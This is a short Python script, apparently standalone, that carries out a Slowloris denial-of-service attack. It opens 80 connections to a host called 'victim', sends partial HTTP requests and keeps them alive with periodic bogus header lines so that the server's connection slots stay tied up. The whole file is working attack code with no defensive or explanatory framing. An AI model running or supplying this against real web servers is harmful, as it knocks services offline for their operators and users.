"""Slowloris: hold many requests open without finishing them."""
import socket
import time

conns = []
for i in range(80):
    s = socket.create_connection(("victim", 80))
    s.send(b"GET /?%d HTTP/1.1\r\nHost: victim\r\n" % i)
    conns.append(s)
for _ in range(5):
    time.sleep(4)
    for s in conns:
        try:
            s.send(b"X-a: b\r\n")
        except OSError:
            pass
